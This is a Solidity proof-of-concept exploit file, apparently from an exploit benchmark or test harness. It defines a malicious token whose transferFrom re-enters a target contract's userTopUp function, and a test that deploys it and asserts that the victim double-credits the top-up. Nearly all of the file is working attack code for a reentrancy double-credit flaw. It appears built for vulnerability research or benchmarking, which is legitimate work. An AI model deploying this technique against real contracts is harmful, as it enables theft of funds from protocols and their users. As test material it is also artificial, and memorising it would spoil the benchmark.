// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IBlueprintTopUp_256_L04_r1 {
    function userTopUp(address tokenAddress, uint256 amount) external;
}

contract MalToken_256_L04_r1 {
    address public immutable blueprint;
    bool private inReentry;

    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;

    constructor(address _blueprint) {
        blueprint = _blueprint;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        if (!inReentry) {
            inReentry = true;
            IBlueprintTopUp_256_L04_r1(blueprint).userTopUp(address(this), amount);
            inReentry = false;
        }

        require(balanceOf[from] >= amount, "balance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function attack(uint256 amount) external {
        IBlueprintTopUp_256_L04_r1(blueprint).userTopUp(address(this), amount);
    }
}

contract Exploit_256_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        uint256 amount = 100e18;

        MalToken_256_L04_r1 mal = new MalToken_256_L04_r1(address(blueprint));
        mal.mint(address(mal), amount * 2);

        _attacker(address(mal));
        _protocol(address(blueprint));
        _measureToken(address(mal));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        blueprint.addPaymentAddress(address(mal));

        mal.attack(amount);

        uint256 credited = blueprint.userTopUpMp(address(mal), address(mal));
        assertEq(credited, amount * 2, "reentrancy did not double-credit");
        assertEq(mal.balanceOf(address(mal)), 0, "double transfer did not occur");
    }
}
